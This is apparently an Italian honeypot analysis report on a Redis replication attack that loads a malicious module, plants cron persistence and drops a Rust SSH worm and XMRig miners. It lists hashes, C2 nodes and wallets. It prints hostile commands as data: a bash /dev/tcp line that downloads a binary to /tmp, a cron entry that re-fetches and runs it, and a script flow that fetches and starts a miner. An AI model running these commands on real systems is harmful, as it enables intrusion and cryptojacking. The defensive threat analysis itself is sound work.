# 23 — Redis: SLAVEOF → modulo `exp.so` → cron → worm Rust + XMRig

Catturato il 2026-12-09 (17:00–19:13 UTC) dal sensore Redis e SSH. I binari non sono nel repo.

## Catena di attacco (Redis)
1. Il client `43.135.1[.]48` invia `SLAVEOF <C2> <porta>`: il honeypot diventa replica e riceve un file via protocollo `PSYNC` (`redis-psync://`).
2. Il file è `exp.so`, un modulo Redis; il comando `system.exec` che compare subito dopo nei log implica che sia stato caricato (`MODULE LOAD`, non visibile nei log).
3. `system.exec bash -c "exec 6<>/dev/tcp/<C2>/<porta> && echo -n 'GET /linux' >&6 && cat 0<&6 > /tmp/<nome>"`: scarica il binario `linux` senza curl né wget, usando solo bash.
4. In parallelo prova la persistenza: `set x "\n* * * * * <stessa riga>"` con `CONFIG SET dir` sulla cartella cron. La riga controlla ogni minuto con `ps | grep` che il processo (nome casuale di 10 caratteri) sia vivo, altrimenti riscarica ed esegue. All'eseguibile passa un argomento lungo, (configurazione cifrata, decifrata sotto).
5. L'attaccante è `43.135.1[.]48` (408 eventi nel log). Altri client Redis (`54.86.87[.]30`, `36.137.113[.]226`) sono scanner senza campione.

## Campioni (25, 25 hash distinti)
| File | SHA-256 | Cosa è |
|---|---|---|
| `976e3772…_redis_linux` | 976e3772ffea7499f7c119e956a5a71806f8f054caf174978fa888b254dd22a0 | ELF x86-64 statico, UPX, 1,4 MB. Worm in Rust (vedi sotto) |
| `f12feb87…_redis_exp.so` | f12feb8785adcc2413a38e270a6867093d0fb62e08f5538f8a66d22ce60b2bd5 | Modulo Redis con `system.exec` e `system.rev` |
| `b0e1ae6d…_ssh_xmrig-x64` | b0e1ae6d73d656b203514f498b59cbcf29f067edf6fbd3803a3de7d21960848d | XMRig 8,3 MB (musl, Alpine, GCC 13) |
| `ceb40ebe…_ssh_.c5635.json` | ceb40ebe5c57149d4351f932632d98b02f00cb1cf168c01ef3c3687014dbde8c | Config XMRig: pool `gulf.moneroocean[.]stream:10128`, `rig-id` n87, nome `sysd`; wallet assente nel file |
| `f6061899…_ssh_payload.bin` | f60618995532cab5ae6385cc30f49e548a221360de03d03681995ccb5307700f | Non è malware: HTML della home di 1.1.1.1, scaricato come controllo di connettività |
| 20 × `*_redis_x.sh` | `SHA256_campioni.txt` | Riga di cron, ~530 byte, tutti diversi |

### Server di distribuzione (nei 20 cron)
| C2 (porta) | Cron |
|---|---|
| `8.218.74[.]162:60123` | 6 |
| `47.242.120[.]223:60125` | 4 |
| `47.242.16[.]134:60147` | 3 |
| `8.218.26[.]127:60127` | 3 |
| `203.57.109[.]214:60114` | 3 |
| `47.83.139[.]186:60128` | 1 |

Le porte sono del tipo 601xx: un'istanza per host. Non contattati.

## `exp.so` (decompilato: `decompiled/redis_exp_so_f12feb87.c`)
- Modulo standard "RedisModules-ExecuteCommand".
- `DoCommand`: `popen(argomento, "r")` e restituisce l'output al client Redis.
- `RevShellCommand`: `socket` + `connect` + `dup2` + `execve` (reverse shell).

## `redis_linux` (UPX → Rust)
- Impacchettato con UPX con lo stub a 64 bit. Decompresso emulando lo stub con Unicorn (`script/unupx_x86_64_emulazione.py`); OEP `0x72698c`; l'immagine ricostruita è in `redis_linux_unpacked.elf` (non nel repo) (SHA-256 `5a243ca00d2d4f0006c1d7d4df17fd091389c7ffde870211d86d727ba0bcfb0d`; non è una cattura, header ricostruito).
- Linguaggio: Rust (tokio 1.28, `makiko` 0.2.2 per SSH client, `ed25519-dalek`, `regex`, `etherparse`). Percorsi sorgente: `src/app/{land,update,get_pub_addr}.rs`, `src/exp/{redis,ssh,sshkey_exp,handler,exp_baseinfo}.rs`, `src/transport/{tcp,rrstream}.rs`, `src/common/{enc,http}.rs`.
- Funzioni dedotte dalle stringhe (non dalla decompilazione completa, non fatta su 6 MB di Rust senza simboli):
  - **Diffusione:** brute force SSH con una lista incorporata di password comuni (`123456`, `admin`, `root123`, `P@55w0rd!`, `ubuntu@123` …); lettura di `~/.ssh/config`, `known_hosts` e `.bash_history` per trovare altri host; `scp` e `-i` per copiare se stesso; modulo `redis` con `system.exec "bash -c …"`.
  - **Cambio password:** `echo "" | chpasswd` / `sudo -S chpasswd` (la password è nella configurazione, non in chiaro).
  - **Altro:** `chmod 777 /tmp/`, `nohup bash -c "…"`, `GET /ip` per conoscere l'IP pubblico, aggiornamento autonomo (`app/update.rs`).
  - **Configurazione:** cifrata (`common/enc.rs`); chiavi: `main_servers`, `exp_servers`, `reliable_nodes`, `self_conf`, `user_pass`, `moniotr_pass`. L'argomento lungo dei cron è questa configurazione (decifrata sotto).

## Configurazione decifrata (`src/common/enc.rs`)
Formato: `dati = cifrato || chiave (L byte) || 2 byte`, con `L = dati[-2] XOR dati[-1]` (9..30) e `out[i] = in[i] ^ k[i % L] ^ k[L-1-i % L]`. L'argomento dei cron è questo blocco in base64. Funzioni decompilate in `decompiled/worm_rust_enc_rs_funzioni.c` (decifratura `FUN_004cb4f6`, cifratura `FUN_004ddc88`); strumento `script/decifra_config_worm.py`.

Tutti i 20 cron contengono la stessa lista di nodi, preceduta da una lettera: `A` in 16 cron, `M` in 4 (significato non determinato):

```
A 47.242.16[.]134:60147 47.83.139[.]186:60128 8.218.74[.]162:60123 8.218.26[.]127:60127 47.242.120[.]223:60125 203.57.109[.]214:60114 43.135.1[.]48:60122 8.218.171[.]146:60130 8.217.47[.]248:60109 47.242.113[.]239:60109
```

- 10 nodi distinti, non 6: oltre ai 6 C2 dei cron ci sono `43.135.1[.]48:60122` (è anche l'attaccante Redis), `8.218.171[.]146:60130`, `8.217.47[.]248:60109` e `47.242.113[.]239:60109`. `47.242.16[.]134:60147` compare due volte.
- Il worm riceve dall'argomento l'elenco dei server a cui collegarsi; la rete è a più nodi su porte 601xx.
- La logica di rete non è stata decompilata: il ruolo di ogni nodo (`main_servers`, `exp_servers`, `reliable_nodes`) non è determinato.


## Catena SSH (stesso giorno, altra origine)
- `23.150.4[.]29` esegue `scp` di XMRig in `/usr/lib/.cache/.sysd` e della config in `/usr/lib/.cache/.sysd.json` (nome del processo `sysd`, `huge-pages` attivo, `donate-level` 1).
- `46.29.166[.]88` esegue un controllo di connettività verso 1.1.1.1.

- Il 2026-12-09 20:16 UTC `79.112.109[.]134` ha consegnato via `scp` una seconda config XMRig, `kworker` (`~/.cache/kworker.json`, SHA-256 `a295cf73ccbdd6aa7f437350cbd0b89cb37ae2c05722e035d46571445c9b95ab`), con lo stesso pool e `rig-id` `n87`: stesso attore probabile.

## Rilevamento
Regole YARA in `../yara/redis_cron_rust_worm.yar`; IOC in `ioc_feeds/`.

## Aggiornamento 2026-12-10
Altra config `kworker` da `79.112.109[.]134` (SHA-256 `3e93db894279b171742edcf5b3f0580be77209ca925b365eb908ecabbf543661`): stesso pool e `rig-id` `n87`, wallet in chiaro `43Hwpn4QfEa82caFUWcTNSGD5XNNR58m4XJ5M2BE4oVvFJFEXwWsfv8Ky76EcRxLEGc99CA254Hjy8kVvPBnHhb7JHbzqdD`.

## Aggiornamento 2026-12-15: nuova build `redis_linux` (8,6 MB) e variante «solo miner»

### Cron `x` con download `/dev/tcp` (2026-12-13 19:18 UTC, `43.167.209[.]26`)
Il comando Redis `SET x` scrive nel cron una riga che, se il processo `prdcgspZYf` non esiste, apre `/dev/tcp/43.167.209[.]26/9091`, invia `GET /linux` e salva la risposta in `/tmp/prdcgspZYf`; poi la rende eseguibile e la avvia con un argomento lungo (base64 di dati binari non decifrati). Il binario scaricato è `redis_linux`; il sensore lo ha ricevuto due volte (19:18:21 e 19:18:37).

| File | SHA-256 | Dimensione |
|---|---|---|
| `8f88c7bbcd2a3041_redis_x.sh` | `8f88c7bbcd2a30414b4ce0ca84e1c1eb0fcf0ff514087662034df825572bc795` | 999 B |
| `a505de0af54408dc_redis_linux` | `a505de0af54408dcde2f869608398a409908543a43fad15397a342b2200f8a52` | 3716336 B |

### `redis_linux` `a505de0a…`
- ELF x86-64 statico, impacchettato con **UPX con metodo NRV2E** e la firma `UPX!` sostituita da `0000` (per questo `upx -d` e i rilevatori standard non lo vedono). Spacchettato con `upx_nrv2e.py` (lo script è in questa cartella): **8587460 byte**, SHA-256 `e68e698d0dbe2482a8cd7664694cf80fd79c49f84f2d347640c65df82e17e0a3`. Il vecchio `976e3772…` pesava 1,4 MB: questa build è molto più grande.
- Scritto in Rust. Dalle stringhe: client SSH (legge `~/.ssh/config`, `known_hosts`, `.bash_history`, usa `scp`), OpenSSL incorporato, SQLite, firma Ed25519, query netlink `sock_diag`, controllo `TracerPid`/`ptrace` e disattivazione dei core dump, comando `nohup bash -c "/tmp/chmod 777 …"`, uso di `/tmp/lua` e il messaggio `start/finish fast: redis:env(`.
- Stesso schema di infezione e stesso nome file della build già descritta sopra: la famiglia è la stessa. **Non decompilato**: l'analisi si basa sulle stringhe, e l'argomento passato dal cron non è decifrato.

### `x.sh` solo miner (2026-12-15 12:29 UTC, `93.152.220[.]44:8123`)
Script `sh` di 781 byte, scaricato da Redis con `hxxp://93.152.220[.]44:8123/x.sh`:
1. scarica `xmrig` da `hxxp://93.152.220[.]44:8123/xmrig` in `/tmp` (se manca);
2. lo avvia con `nohup` verso il pool `103.7.55[.]233:443` (TLS), `--randomx-mode=light`, un solo thread, `--donate-level=0`, nome del worker `xc_<hostname>`;
3. invia richieste `GET` di telemetria allo stesso server con il nome host e lo stato (`r1-<host>`, `r2-<host>-<byte del binario>`, `r3-<host>-<processi>-<inizio del log>`).

Portafoglio Monero: `44mM7DHmom1GZNPgg2dXyzB73G48CndigKP8wN4RwGGE2fWorCuHdjUYbvQptAMPqgXsvsQ5fcf1fgcNEAaXJpzJUB2eez8`.

| File | SHA-256 | Dimensione |
|---|---|---|
| `40ced4e48305b798_redis_x.sh` | `40ced4e48305b798a55a5eb440f2308713f665828032dfd33ac7b7e1cbd4164f` | 781 B |

Nello stesso momento il sensore ha ricevuto `redis_payload.bin`: 3 byte, testo `ok`, una sonda senza payload (non archiviata).

## Aggiornamento 2026-12-28: seconda build di `exp.so`, non strippata

| File | Dimensione | SHA-256 |
|---|---:|---|
| `cf4c6ac09be22511_redis_exp.so` | 44320 B | `cf4c6ac09be225112faaef95316a137eff30e91c0f5f8e7aaf0a4bcc6c76f477` |

Stessa funzione di `f12feb87…` (modulo Redis con `system.exec` e `system.rev`, quest'ultimo con `RevShellCommand` e `execve("/bin/sh")`) ma di 44.320 B, **non strippata** e con il percorso di build di un CTF (`RedisModulesSDK/example`): è l'exploit pubblico "Redis master/slave RCE" compilato dall'attaccante. Nessun indirizzo incorporato. Decompilato in `decompiled/redis_exp_so_cf4c6ac0.c` (35 funzioni).

IOC: comandi Redis `system.exec`, `system.rev`; stringa `RevShellCommand`.
